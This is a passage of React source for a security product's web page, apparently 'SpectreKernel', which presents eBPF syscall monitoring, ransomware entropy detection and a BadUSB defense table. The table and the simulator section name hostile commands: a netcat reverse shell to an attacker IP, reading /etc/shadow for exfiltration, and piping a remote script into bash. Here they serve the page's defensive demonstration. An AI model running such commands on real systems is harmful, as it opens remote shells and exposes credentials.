              {/* Sub-Tab Navigation Bar */}
              <div className={`flex items-center gap-1.5 p-1 rounded-xl border overflow-x-auto text-[11px] font-mono font-bold ${darkMode ? 'bg-slate-950/80 border-slate-800' : 'bg-slate-100 border-slate-300'
                }`}>
                <button
                  onClick={() => setTelemetrySubTab('all')}
                  className={`px-3 py-1.5 rounded-lg transition-all shrink-0 ${telemetrySubTab === 'all'
                      ? 'bg-cyan-600 text-white shadow-xs'
                      : darkMode ? 'text-slate-400 hover:text-slate-200' : 'text-slate-600 hover:text-slate-900'
                    }`}
                >
                  All Syscalls ({telemetryData.telemetry.length})
                </button>
                <button
                  onClick={() => setTelemetrySubTab('threats')}
                  className={`px-3 py-1.5 rounded-lg transition-all shrink-0 ${telemetrySubTab === 'threats'
                      ? 'bg-rose-600 text-white shadow-xs'
                      : darkMode ? 'text-slate-400 hover:text-slate-200' : 'text-slate-600 hover:text-slate-900'
                    }`}
                >
                  Threat Detections ({telemetryData.telemetry.filter(t => t.is_suspicious).length})
                </button>
                <button
                  onClick={() => setTelemetrySubTab('fim')}
                  className={`px-3 py-1.5 rounded-lg transition-all shrink-0 ${telemetrySubTab === 'fim'
                      ? 'bg-indigo-600 text-white shadow-xs'
                      : darkMode ? 'text-slate-400 hover:text-slate-200' : 'text-slate-600 hover:text-slate-900'
                    }`}
                >
                  FIM Tamper Logs ({telemetryData.fim_violations.length})
                </button>
                <button
                  onClick={() => setTelemetrySubTab('soar')}
                  className={`px-3 py-1.5 rounded-lg transition-all shrink-0 ${telemetrySubTab === 'soar'
                      ? 'bg-purple-600 text-white shadow-xs'
                      : darkMode ? 'text-slate-400 hover:text-slate-200' : 'text-slate-600 hover:text-slate-900'
                    }`}
                >
                  SOAR Incidents ({telemetryData.soar_reports.length})
                </button>
                <button
                  onClick={() => setTelemetrySubTab('rules')}
                  className={`px-3 py-1.5 rounded-lg transition-all shrink-0 ${telemetrySubTab === 'rules'
                      ? 'bg-emerald-600 text-white shadow-xs'
                      : darkMode ? 'text-slate-400 hover:text-slate-200' : 'text-slate-600 hover:text-slate-900'
                    }`}
                >
                  Active Rules ({telemetryData.active_rules.length})
                </button>
              </div>

              {/* Telemetry Stream Display Area */}
              <div className="space-y-2 min-h-[220px] max-h-[420px] overflow-y-auto pr-1">
                {/* 1. Offline Banner if Engine is Disconnected */}
                {!engineConnected && (
                  <div className={`p-5 rounded-2xl border space-y-3 ${darkMode ? 'bg-slate-950/70 border-rose-500/30' : 'bg-rose-50/80 border-rose-200'
                    }`}>
                    <div className="flex items-center gap-2 text-rose-600 dark:text-rose-400 font-mono font-bold text-xs">
                      <AlertTriangle className="w-4 h-4 shrink-0" />
                      <span>SPECTRE KERNEL ENGINE IS CURRENTLY OFFLINE</span>
                    </div>
                    <p className={`text-xs leading-relaxed ${darkMode ? 'text-slate-300' : 'text-slate-700'}`}>
                      <strong>Zero Mock Policy:</strong> No artificial dummy logs are injected. To view live Ring 0 telemetry, start the engine:
                    </p>
                    <div className="p-3 rounded-xl bg-slate-950 text-cyan-300 font-mono text-[11px] border border-slate-800 space-y-2">
                      <code>python daemon/spectre_engine.py  # (or sudo python3 on Linux)</code>
                      <div className="flex flex-col sm:flex-row gap-2 pt-1">
                        <input
                          type="password"
                          placeholder="Paste X-Spectre-Token from logs/node_auth.token"
                          value={nodeToken}
                          onChange={(e) => {
                            const v = e.target.value;
                            setNodeToken(v);
                            if (v.trim()) {
                              sessionStorage.setItem('spectre_node_token', v.trim());
                            } else {
                              sessionStorage.removeItem('spectre_node_token');
                            }
                          }}
                          className="flex-1 bg-slate-900 border border-slate-700 rounded-lg px-2.5 py-1 text-slate-200 outline-none"
                        />
                      </div>
                    </div>
                  </div>
                )}

                {/* 2. Connected but No Events in Current View */}
                {engineConnected && (
                  <>
                    {telemetrySubTab === 'all' && telemetryData.telemetry.length === 0 && (
                      <div className={`p-6 rounded-2xl border text-center font-mono space-y-2 ${darkMode ? 'bg-slate-950/50 border-slate-800' : 'bg-white/60 border-slate-200'
                        }`}>
                        <span className="text-cyan-500 font-bold block text-sm">// RING 0 PROBES ACTIVE & LISTENING</span>
                        <p className={`text-xs ${darkMode ? 'text-slate-400' : 'text-slate-600'}`}>
                          0 processes executed since engine start. Run any command (e.g. <code className="text-cyan-600">ls -la</code> or <code className="text-cyan-600">curl</code>) in Linux to observe live sys_enter_execve telemetry.
                        </p>
                      </div>
                    )}

                    {telemetrySubTab === 'threats' && telemetryData.telemetry.filter(t => t.is_suspicious).length === 0 && (
                      <div className={`p-6 rounded-2xl border text-center font-mono space-y-2 ${darkMode ? 'bg-slate-950/50 border-slate-800' : 'bg-white/60 border-slate-200'
                        }`}>
                        <span className="text-emerald-500 font-bold block text-sm">// ZERO ACTIVE THREATS</span>
                        <p className={`text-xs ${darkMode ? 'text-slate-400' : 'text-slate-600'}`}>
                          System kernel is clean. Run <code className="text-rose-500 font-bold">bash tests/test_reverse_shell.sh</code> to trigger a simulated attack intercept.
                        </p>
                      </div>
                    )}

                    {telemetrySubTab === 'fim' && telemetryData.fim_violations.length === 0 && (
                      <div className={`p-6 rounded-2xl border text-center font-mono space-y-2 ${darkMode ? 'bg-slate-950/50 border-slate-800' : 'bg-white/60 border-slate-200'
                        }`}>
                        <span className="text-indigo-500 font-bold block text-sm">// FIM INTEGRITY VERIFIED</span>
                        <p className={`text-xs ${darkMode ? 'text-slate-400' : 'text-slate-600'}`}>
                          All monitored paths (/etc/hosts) match cryptographic SHA-256 baselines. No tampering detected.
                        </p>
                      </div>
                    )}

                    {telemetrySubTab === 'soar' && telemetryData.soar_reports.length === 0 && (
                      <div className={`p-6 rounded-2xl border text-center font-mono space-y-2 ${darkMode ? 'bg-slate-950/50 border-slate-800' : 'bg-white/60 border-slate-200'
                        }`}>
                        <span className="text-purple-500 font-bold block text-sm">// SOAR REPOSITORY READY</span>
                        <p className={`text-xs ${darkMode ? 'text-slate-400' : 'text-slate-600'}`}>
                          No mitigation incidents recorded in session. Automated SIGKILL playbook is primed on trigger.
                        </p>
                      </div>
                    )}
                  </>
                )}

                {/* 3. Render Events List (All / Threats) */}
                {(telemetrySubTab === 'all' || telemetrySubTab === 'threats') && (
                  (telemetrySubTab === 'all' ? telemetryData.telemetry : telemetryData.telemetry.filter(t => t.is_suspicious)).map((ev, idx) => (
                    <div
                      key={idx}
                      className={`p-3 rounded-2xl border font-mono text-xs transition-all ${ev.is_suspicious
                          ? darkMode ? 'bg-rose-950/40 border-rose-800/80 text-rose-200' : 'bg-rose-50 border-rose-300 text-rose-900 shadow-xs'
                          : darkMode ? 'bg-slate-950/70 border-slate-800 text-slate-300' : 'bg-white/80 border-slate-200 text-slate-800 shadow-xs'
                        }`}
                    >
                      <div className="flex flex-wrap items-center justify-between gap-2">
                        <div className="flex items-center gap-2">
                          <span className={`px-2 py-0.5 rounded-md text-[10px] font-bold ${ev.is_suspicious
                              ? 'bg-rose-600 text-white animate-pulse'
                              : darkMode ? 'bg-cyan-950 text-cyan-400 border border-cyan-800' : 'bg-cyan-50 text-cyan-800 border border-cyan-200'
                            }`}>
                            {ev.is_suspicious ? '🚨 THREAT' : 'SYS_EXECVE'}
                          </span>
                          <span className="font-bold text-xs">{ev.name}</span>
                          <span className="text-[11px] text-slate-500">PID: {ev.pid}</span>
                          {ev.uid !== undefined && <span className="text-[11px] text-slate-500">UID: {ev.uid}</span>}
                        </div>

                        <div className="flex items-center gap-2 text-[11px]">
                          {ev.entropy > 0 && (
                            <span className={`px-2 py-0.5 rounded-md font-bold ${ev.entropy >= 7.0
                                ? 'bg-rose-500/20 text-rose-400 border border-rose-500/40'
                                : 'bg-slate-800 text-slate-300'
                              }`}>
                              H(X): {ev.entropy.toFixed(3)}
                            </span>
                          )}
                          <span className="px-2 py-0.5 rounded-md font-mono text-[10px] font-bold bg-cyan-500/10 text-cyan-400 border border-cyan-500/30">
                            {ev.latency_us != null && ev.latency_us >= 0 ? `Measured: ${ev.latency_us}µs` : 'Not Measured'}
                          </span>
                          <span className={`px-2 py-0.5 rounded-md font-bold ${ev.action.includes('SIGKILL') || ev.action.includes('NEUTRALIZED')
                              ? 'bg-rose-600 text-white'
                              : 'bg-emerald-600/20 text-emerald-600 dark:text-emerald-400 border border-emerald-500/30'
                            }`}>
                            {ev.action}
                          </span>
                          <span className="text-slate-400 text-[10px]">[{ev.timestamp}]</span>
                        </div>
                      </div>

                      <div className="mt-1.5 text-[11px] text-slate-500 flex flex-wrap items-center gap-3">
                        {ev.filename && <span>Target: <code className="text-slate-400">{ev.filename}</code></span>}
                        {ev.threat_desc && <span className="text-rose-500 font-semibold">• {ev.threat_desc}</span>}
                        <span className="text-cyan-500 font-mono text-[10px]">
                          • Latency: {ev.latency_us != null && ev.latency_us >= 0 ? `${ev.latency_us}µs` : 'Not Measured'}
                        </span>
                      </div>
                    </div>
                  ))
                )}

                {/* 4. Render FIM Violations */}
                {telemetrySubTab === 'fim' && telemetryData.fim_violations.map((f, idx) => (
                  <div
                    key={idx}
                    className={`p-3.5 rounded-2xl border font-mono text-xs ${darkMode ? 'bg-indigo-950/30 border-indigo-800/60 text-indigo-200' : 'bg-indigo-50 border-indigo-200 text-indigo-900'
                      }`}
                  >
                    <div className="flex items-center justify-between">
                      <div className="flex items-center gap-2">
                        <Lock className="w-4 h-4 text-indigo-500" />
                        <span className="font-bold">{f.file}</span>
                      </div>
                      <span className="text-slate-400 text-[10px]">[{f.timestamp}]</span>
                    </div>
                    <div className="mt-1 text-[11px] text-emerald-500 font-semibold">
                      🛡️ {f.action}
                    </div>
                  </div>
                ))}

                {/* 5. Render SOAR Forensics */}
                {telemetrySubTab === 'soar' && telemetryData.soar_reports.map((s, idx) => (
                  <div
                    key={idx}
                    className={`p-3.5 rounded-2xl border font-mono text-xs space-y-1.5 ${darkMode ? 'bg-slate-950/70 border-purple-800/60 text-slate-200' : 'bg-purple-50/80 border-purple-200 text-purple-950'
                      }`}
                  >
                    <div className="flex items-center justify-between">
                      <span className="font-bold text-purple-600 dark:text-purple-400">{s.incident_id || `INCIDENT-${idx}`}</span>
                      <span className="text-slate-400 text-[10px]">[{s.timestamp}]</span>
                    </div>
                    <div className="flex flex-wrap items-center gap-3 text-[11px]">
                      <span>Threat: <strong>{s.threat_type}</strong></span>
                      <span>Process: <code>{s.process_name} (PID {s.pid})</code></span>
                      <span className="text-rose-500 font-bold">• Mitigation: {s.mitigation}</span>
                    </div>
                  </div>
                ))}

                {/* 6. Render Active Rules */}
                {telemetrySubTab === 'rules' && (
                  <div className="grid grid-cols-1 sm:grid-cols-3 gap-2.5">
                    {telemetryData.active_rules.map((r, idx) => (
                      <div
                        key={idx}
                        className={`p-3 rounded-2xl border font-mono text-xs space-y-1 ${darkMode ? 'bg-slate-950/60 border-slate-800' : 'bg-white/70 border-slate-200'
                          }`}
                      >
                        <div className="flex items-center justify-between">
                          <span className="text-[10px] text-cyan-500 font-bold">{r.rule_id}</span>
                          <span className="text-[9px] px-1.5 py-0.5 rounded bg-rose-500/20 text-rose-400 font-bold">{r.severity}</span>
                        </div>
                        <div className="font-bold text-xs">{r.name}</div>
                        <div className="text-[10px] text-slate-500">Action: {r.condition?.action || 'ENFORCE'}</div>
                      </div>
                    ))}
                  </div>
                )}
              </div>
            </div>
          )}

          {/* VIEWPORT 1: TERMINAL SCRIPT */}
          {activeViewport === 'terminal' && (
            <div className="pt-6 space-y-4 text-xs font-sans relative z-10 animate-fade-in">
              <div className="flex items-center justify-between font-mono">
                <span className={darkMode ? 'text-slate-300' : 'text-slate-600'}>// AUTOMATED SETUP TERMINAL SCRIPT</span>
                <span className="text-emerald-700 font-bold text-[11px] bg-emerald-50 px-2.5 py-0.5 rounded-full border border-emerald-200">
                  Zero Typing Needed
                </span>
              </div>

              {/* Genuine Dynamic Flags Selector */}
              <div className={`p-3 rounded-2xl border flex flex-col sm:flex-row items-center justify-between gap-3 text-xs ${darkMode ? 'bg-slate-950/60 border-slate-800' : 'bg-white/70 border-slate-200'
                }`}>
                <div className="flex items-center gap-2">
                  <Sliders className="w-4 h-4 text-cyan-500" />
                  <span className={`font-mono font-bold ${darkMode ? 'text-slate-300' : 'text-slate-700'}`}>
                    Installer Flags:
                  </span>
                </div>

                <div className="flex flex-wrap items-center gap-2">
                  {/* Mode Toggle */}
                  <div className={`flex items-center gap-1 p-1 rounded-xl border ${darkMode ? 'bg-slate-900 border-slate-800' : 'bg-slate-100 border-slate-300'}`}>
                    <button
                      onClick={() => setInstallMode('enforce')}
                      className={`px-2.5 py-1 rounded-lg text-[11px] font-bold font-mono transition-all ${installMode === 'enforce' ? 'bg-cyan-600 text-white shadow-sm' : darkMode ? 'text-slate-400' : 'text-slate-600'
                        }`}
                    >
                      --mode=enforce
                    </button>
                    <button
                      onClick={() => setInstallMode('audit')}
                      className={`px-2.5 py-1 rounded-lg text-[11px] font-bold font-mono transition-all ${installMode === 'audit' ? 'bg-purple-600 text-white shadow-sm' : darkMode ? 'text-slate-400' : 'text-slate-600'
                        }`}
                    >
                      --mode=audit
                    </button>
                  </div>

                  {/* Entropy Toggle */}
                  <div className={`flex items-center gap-1 p-1 rounded-xl border ${darkMode ? 'bg-slate-900 border-slate-800' : 'bg-slate-100 border-slate-300'}`}>
                    <button
                      onClick={() => setEntropyLevel('7.0')}
                      className={`px-2.5 py-1 rounded-lg text-[11px] font-bold font-mono transition-all ${entropyLevel === '7.0' ? 'bg-emerald-600 text-white shadow-sm' : darkMode ? 'text-slate-400' : 'text-slate-600'
                        }`}
                    >
                      --entropy=7.0
                    </button>
                    <button
                      onClick={() => setEntropyLevel('7.5')}
                      className={`px-2.5 py-1 rounded-lg text-[11px] font-bold font-mono transition-all ${entropyLevel === '7.5' ? 'bg-rose-600 text-white shadow-sm' : darkMode ? 'text-slate-400' : 'text-slate-600'
                        }`}
                    >
                      --entropy=7.5
                    </button>
                  </div>
                </div>
              </div>

              {/* Dynamic Flag Explanation Banner */}
              <div className={`p-3 rounded-2xl border text-xs flex items-start gap-2.5 transition-all ${darkMode ? 'bg-slate-900/50 border-slate-800 text-slate-300' : 'bg-cyan-50/70 border-cyan-200 text-cyan-950'
                }`}>
                <Info className="w-4 h-4 text-cyan-600 shrink-0 mt-0.5" />
                <div className="space-y-0.5">
                  <span className="font-bold text-[11px] block font-mono text-cyan-700">
                    FLAG EXPLANATION:
                  </span>
                  <p className="text-[11px] leading-normal font-semibold">
                    {installMode === 'enforce' ? (
                      <span><strong>--mode=enforce:</strong> Active Protection — Sends instant <code className="font-mono text-cyan-600 font-bold">SIGKILL (9)</code> to terminate ransomware processes on detection.</span>
                    ) : (
                      <span><strong>--mode=audit:</strong> Passive Telemetry — Logs threat events to <code className="font-mono text-purple-600 font-bold">/var/log/spectrekernel.log</code> without terminating processes.</span>
                    )}
                    {' '}
                    {entropyLevel === '7.0' ? (
                      <span><strong>--entropy=7.0:</strong> Strict Sensitivity — Blocks high-entropy write bursts ($H \ge 7.0$) to halt zero-day ransomware bursts immediately.</span>
                    ) : (
                      <span><strong>--entropy=7.5:</strong> Standard Baseline — Allows heavy media/database operations while catching high-entropy encryption streams ($H \ge 7.5$).</span>
                    )}
                  </p>
                </div>
              </div>

              <div className={`p-4 rounded-2xl border flex flex-col sm:flex-row sm:items-center justify-between gap-3 font-mono shadow-inner ${darkMode ? 'bg-slate-950 border-slate-800 text-cyan-300' : 'bg-slate-900 text-cyan-300 border-slate-800'
                }`}>
                <span className="text-xs font-bold break-all">
                  {getDynamicInstallCommand()}
                </span>
                <button
                  onClick={handleCopyCommand}
                  className="bg-cyan-500 hover:bg-cyan-400 text-slate-950 font-bold px-4 py-2.5 rounded-xl text-xs transition-all flex items-center gap-1.5 whitespace-nowrap shadow-sm"
                >
                  {copiedCmd ? <CheckCircle2 className="w-4 h-4" /> : <Copy className="w-4 h-4" />}
                  {copiedCmd ? 'Copied!' : 'Copy Command'}
                </button>
              </div>

              <p className={`text-xs leading-relaxed font-semibold ${darkMode ? 'text-slate-400' : 'text-slate-600'}`}>
                Paste this command into your terminal to automatically install SpectreKernel eBPF probes with your selected parameters.
              </p>
            </div>
          )}

          {/* VIEWPORT 2: KERNEL ARCHITECTURE FLOW */}
          {activeViewport === 'architecture' && (
            <div className="pt-6 space-y-6 text-xs font-sans relative z-10 animate-fade-in">
              <div className="font-mono text-xs font-semibold text-slate-500">
                // RING 0 BOUNDARY INTERCEPT STEPS
              </div>

              <div className="grid grid-cols-1 sm:grid-cols-3 gap-4">
                <div className={`p-5 rounded-2xl border space-y-2 ${darkMode ? 'bg-slate-950/60 border-slate-800' : 'bg-white/60 border-slate-200'}`}>
                  <div className="text-cyan-700 font-bold flex items-center gap-2 text-sm">
                    <Activity className="w-4 h-4 text-cyan-600" /> 1. Syscall Intercept
                  </div>
                  <p className={`leading-relaxed font-semibold ${darkMode ? 'text-slate-300' : 'text-slate-700'}`}>
                    Hooks directly into <code className="text-cyan-800 font-mono">sys_enter_execve</code> system call before execution starts.
                  </p>
                </div>

                <div className={`p-5 rounded-2xl border space-y-2 ${darkMode ? 'bg-slate-950/60 border-slate-800' : 'bg-white/60 border-slate-200'}`}>
                  <div className="text-purple-700 font-bold flex items-center gap-2 text-sm">
                    <Flame className="w-4 h-4 text-purple-600" /> 2. Entropy Check
                  </div>
                  <p className={`leading-relaxed font-semibold ${darkMode ? 'text-slate-300' : 'text-slate-700'}`}>
                    Evaluates mathematical write entropy ($H &gt; 7.0$) to detect zero-day ransomware bursts instantly.
                  </p>
                </div>

                <div className={`p-5 rounded-2xl border space-y-2 ${darkMode ? 'bg-slate-950/60 border-slate-800' : 'bg-white/60 border-slate-200'}`}>
                  <div className="text-rose-700 font-bold flex items-center gap-2 text-sm">
                    <ShieldAlert className="w-4 h-4 text-rose-600" /> 3. Microsecond Action
                  </div>
                  <p className={`leading-relaxed font-semibold ${darkMode ? 'text-slate-300' : 'text-slate-700'}`}>
                    Dispatches automated SIGKILL containment across the process tree within 1.2–3.4 ms end-to-end.
                  </p>
                </div>
              </div>
            </div>
          )}

          {/* VIEWPORT 3: LIVE ATTACK SIMULATOR */}
          {activeViewport === 'simulator' && (
            <div className="pt-6 space-y-4 text-xs font-sans relative z-10 animate-fade-in">
              <div className="flex items-center justify-between">
                <span className="font-semibold font-mono text-slate-500">// INTERACTIVE WORKFLOW PREVIEW (DEMO)</span>
                <button
                  onClick={runAttackSimulation}
                  disabled={simState.running}
                  className="bg-emerald-600 hover:bg-emerald-500 text-white font-bold px-4 py-2 rounded-xl flex items-center gap-2 text-xs transition-all disabled:opacity-50 shadow-sm"
                >
                  <Play className="w-4 h-4 fill-white" />
                  {simState.running ? 'Running Preview...' : 'Preview Attack Flow'}
                </button>
              </div>

              <div className="space-y-2.5 min-h-[140px] text-xs font-mono py-3 px-4 rounded-2xl border bg-slate-950 text-white border-slate-800 shadow-inner">
                {simState.logs.map((log, idx) => (
                  <div
                    key={idx}
                    className={`flex items-start gap-2.5 ${log.includes('SIGKILL') || log.includes('ACTION')
                        ? 'text-rose-400 font-bold animate-pulse'
                        : log.includes('Entropy')
                          ? 'text-amber-300 font-semibold'
                          : 'text-cyan-300'
                      }`}
                  >
                    <span className="w-1.5 h-1.5 rounded-full bg-cyan-400 mt-1.5 shrink-0" />
                    <span>{log}</span>
                  </div>
                ))}
              </div>

              {/* Real Linux Kernel Attack Execution Commands (Zero Mock Testing) */}
              <div className={`p-4 rounded-2xl border space-y-3 font-mono ${darkMode ? 'bg-slate-950/60 border-slate-800' : 'bg-white/70 border-slate-200'
                }`}>
                <div className="flex items-center justify-between">
                  <div className="flex items-center gap-2">
                    <Terminal className="w-4 h-4 text-rose-500" />
                    <span className="font-bold text-xs text-rose-600 dark:text-rose-400">
                      LIVE LINUX KERNEL ATTACK SCRIPTS (WSL2 / LINUX)
                    </span>
                  </div>
                  <span className={`text-[10px] px-2 py-0.5 rounded-full border ${darkMode ? 'bg-slate-900 border-slate-700 text-slate-400' : 'bg-slate-100 border-slate-300 text-slate-600'
                    }`}>
                    tests/ directory
                  </span>
                </div>

                <p className={`text-[11px] font-sans ${darkMode ? 'text-slate-400' : 'text-slate-600'}`}>
                  Run these real exploit payloads in your WSL2/Linux terminal to test SpectreKernel eBPF kernel enforcement live:
                </p>

                <div className="space-y-2 text-[11px]">
                  {[
                    {
                      id: 'shell',
                      name: '1. Netcat Reverse Shell Attack',
                      cmd: 'bash tests/test_reverse_shell.sh',
                      desc: 'Spawns socket connection to port 4444 -> Engine sends instant SIGKILL (9)'
                    },
                    {
                      id: 'ransom',
                      name: '2. Ransomware Encryption Burst',
                      cmd: 'python3 tests/test_ransomware.py',
                      desc: 'Generates high-entropy bytes -> Shannon Math Engine triggers SIGKILL'
                    },
                    {
                      id: 'fim',
                      name: '3. /etc/hosts Tampering (FIM)',
                      cmd: 'python3 tests/test_fim_tamper.py',
                      desc: 'Modifies critical config file -> Engine auto-restores baseline SHA-256'
                    }
                  ].map((test) => (
                    <div key={test.id} className="p-2.5 rounded-xl border bg-slate-900 border-slate-800 text-slate-200 flex flex-col sm:flex-row sm:items-center justify-between gap-2">
                      <div className="space-y-0.5">
                        <div className="font-bold text-cyan-400 text-xs">{test.name}</div>
                        <code className="text-emerald-400 block">{test.cmd}</code>
                        <div className="text-[10px] text-slate-400 font-sans">{test.desc}</div>
                      </div>
                      <button
                        onClick={() => {
                          playMechanicalSwitchSound(!soundEnabled, 'down');
                          navigator.clipboard.writeText(test.cmd);
                          setCopiedAttackCmd(test.id);
                          setTimeout(() => setCopiedAttackCmd(null), 2500);
                        }}
                        className="px-3 py-1.5 rounded-lg text-[10px] font-bold transition-all bg-slate-800 hover:bg-slate-700 text-white flex items-center gap-1.5 self-end sm:self-auto shrink-0"
                      >
                        {copiedAttackCmd === test.id ? <Check className="w-3.5 h-3.5 text-emerald-400" /> : <Copy className="w-3.5 h-3.5 text-cyan-400" />}
                        <span>{copiedAttackCmd === test.id ? 'COPIED!' : 'COPY CMD'}</span>
                      </button>
                    </div>
                  ))}
                </div>
              </div>
            </div>
          )}
        </div>
      </section>

      {/* 5. BADUSB DEFENSE MATRIX (LIGHT FROST TABLE) */}
      <section id="hardware" className="py-12 px-6 max-w-5xl mx-auto relative z-10">
        <div className={`p-8 rounded-3xl border backdrop-blur-sm shadow-md space-y-6 ${darkMode
            ? 'bg-slate-900/25 border-slate-800/60 shadow-slate-950/30'
            : 'bg-white/35 border-white/60 shadow-slate-200/40'
          }`}>
          <div className="flex items-center justify-between">
            <div>
              <h2 className={`text-xl font-black ${darkMode ? 'text-white' : 'text-slate-950'}`}>Universal BadUSB Hardware Mitigation</h2>
              <p className={`text-xs font-semibold mt-0.5 ${darkMode ? 'text-slate-400' : 'text-slate-600'}`}>
                User-mode HID allowlisting, Pre-ENTER command filtering, and process monitoring.
              </p>
            </div>
            <span className="text-xs font-mono font-bold text-slate-800 bg-slate-100 border border-slate-300 px-3 py-1 rounded-full">
              {engineConnected ? 'STATUS: DAEMON CONNECTED' : 'STATUS: USER-MODE GUARD'}
            </span>
          </div>

          <div className="overflow-x-auto">
            <table className="w-full text-left text-xs font-sans border-collapse">
              <thead>
                <tr className={`border-b font-mono ${darkMode ? 'border-slate-800 text-slate-400' : 'border-slate-300/80 text-slate-500'}`}>
                  <th className="py-3 px-4 font-bold">Attack Device</th>
                  <th className="py-3 px-4 font-bold">Transmission Vector</th>
                  <th className="py-3 px-4 font-bold">Injected Command</th>
                  <th className="py-3 px-4 font-bold">Mitigation Status</th>
                </tr>
              </thead>
              <tbody className={`divide-y font-semibold ${darkMode ? 'divide-slate-800 text-slate-300' : 'divide-slate-200 text-slate-800'}`}>
                <tr>
                  <td className={`py-3 px-4 font-black ${darkMode ? 'text-white' : 'text-slate-950'}`}>Flipper Zero (BadUSB)</td>
                  <td className="py-3 px-4">USB Type-C HID</td>
                  <td className="py-3 px-4 font-mono text-slate-500">nc -e /bin/bash &lt;IP&gt;</td>
                  <td className="py-3 px-4 font-bold text-emerald-600 font-mono">Neutralized (SIGKILL)</td>
                </tr>
                <tr>
                  <td className={`py-3 px-4 font-black ${darkMode ? 'text-white' : 'text-slate-950'}`}>M5StickC Plus (ESP32)</td>
                  <td className="py-3 px-4">Wireless Bluetooth BLE</td>
                  <td className="py-3 px-4 font-mono text-slate-500">python3 ransomware.py</td>
                  <td className="py-3 px-4 font-bold text-emerald-600 font-mono">Neutralized (SIGKILL)</td>
                </tr>
                <tr>
                  <td className={`py-3 px-4 font-black ${darkMode ? 'text-white' : 'text-slate-950'}`}>USB Rubber Ducky</td>
                  <td className="py-3 px-4">USB HID Keyboard</td>
                  <td className="py-3 px-4 font-mono text-slate-500">cat /etc/shadow &gt; exfil</td>
                  <td className="py-3 px-4 font-bold text-indigo-600 font-mono">FIM Rollback Restored</td>
                </tr>
                <tr>
                  <td className={`py-3 px-4 font-black ${darkMode ? 'text-white' : 'text-slate-950'}`}>Hak5 KeyCroc</td>
                  <td className="py-3 px-4">Inline Hardware Sniffer</td>
                  <td className="py-3 px-4 font-mono text-slate-500">curl malicious.sh | bash</td>
                  <td className="py-3 px-4 font-bold text-emerald-600 font-mono">Neutralized (SIGKILL)</td>
                </tr>
              </tbody>
            </table>
          </div>
        </div>
      </section>

      {/* 6. TECHNICAL FAQ ACCORDION SECTION */}
      <section className="py-12 px-6 max-w-4xl mx-auto relative z-10 space-y-6">
        <div className="text-center space-y-2">
          <div className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-cyan-500/10 text-cyan-700 border border-cyan-500/30 text-xs font-bold font-mono">
            <HelpCircle className="w-3.5 h-3.5 text-cyan-600" /> // TECHNICAL ARCHITECTURE FAQ
          </div>
          <h2 className={`text-2xl sm:text-3xl font-black ${darkMode ? 'text-white' : 'text-slate-950'}`}>Frequently Asked Questions</h2>
          <p className={`text-xs sm:text-sm font-semibold max-w-md mx-auto ${darkMode ? 'text-slate-400' : 'text-slate-600'}`}>
            Everything you need to know about SpectreKernel eBPF probes and Ring 0 execution.
          </p>
        </div>

        <div className="space-y-3">
          {[
            {
              q: "How does SpectreKernel hook system calls without loading Kernel Modules (.ko)?",
              a: "SpectreKernel utilizes Linux eBPF (Extended Berkeley Packet Filter) Tracepoints attached directly to sys_enter_execve. Because eBPF bytecode is validated by the kernel verifier before execution, it runs safely in Ring 0 without requiring custom kernel modules or risking kernel panics."
            },
            {
              q: "What is Shannon Entropy (H ≥ 7.0) and how does it detect Zero-Day Ransomware?",
              a: "Shannon Entropy measures byte-level randomness in disk writes. Normal files (text, source code, images) have predictable entropy (H < 6.0), whereas encrypted or ransomware-packed files exhibit near-maximum entropy (H ≈ 8.0). SpectreKernel detects rapid high-entropy bursts in real time and issues a SIGKILL signal."
            },
            {
              q: "Are administrative root privileges required to run SpectreKernel?",
              a: "Yes. Loading eBPF maps and attaching Tracepoints to system call boundaries requires CAP_BPF or CAP_SYS_ADMIN privileges in Linux. Installation must be executed as root or using sudo."
            },
            {
              q: "Can SpectreKernel mitigate BadUSB and hardware HID attacks?",
              a: "Yes! When malicious HID hardware (e.g. Flipper Zero or USB Rubber Ducky) injects automated keystrokes to launch reverse shells or execute malicious binaries, SpectreKernel catches the sys_enter_execve syscall immediately and terminates the process tree."
            }
          ].map((faq, idx) => (
            <div
              key={idx}
              className={`rounded-2xl border transition-all overflow-hidden ${darkMode ? 'bg-slate-900/30 border-slate-800' : 'bg-white/50 border-slate-200/80 shadow-sm'
                }`}
            >
              <button
                onClick={() => setOpenFaq(openFaq === idx ? null : idx)}
                className="w-full p-5 text-left flex items-center justify-between gap-4 font-bold text-xs sm:text-sm select-none"
              >
                <span className={darkMode ? 'text-white' : 'text-slate-950'}>{faq.q}</span>
                <ChevronDown className={`w-4 h-4 shrink-0 transition-transform duration-200 ${openFaq === idx ? 'rotate-180 text-cyan-500' : 'text-slate-400'
                  }`} />
              </button>
              {openFaq === idx && (
                <div className={`px-5 pb-5 text-xs leading-relaxed font-semibold border-t pt-3 ${darkMode ? 'border-slate-800 text-slate-300' : 'border-slate-200 text-slate-700'
                  }`}>
                  {faq.a}
                </div>
              )}
            </div>
          ))}
        </div>
      </section>

      {/* Footer */}
      <footer className={`border-t py-8 px-6 text-center text-xs font-sans relative z-10 font-bold ${darkMode ? 'border-slate-800 text-slate-400 bg-[#070b14]' : 'border-slate-200 text-slate-500 bg-white'
        }`}>
        <p>SpectreKernel Enterprise Security Platform © 2026 — All Rights Reserved.</p>
      </footer>
    </div>
  );
}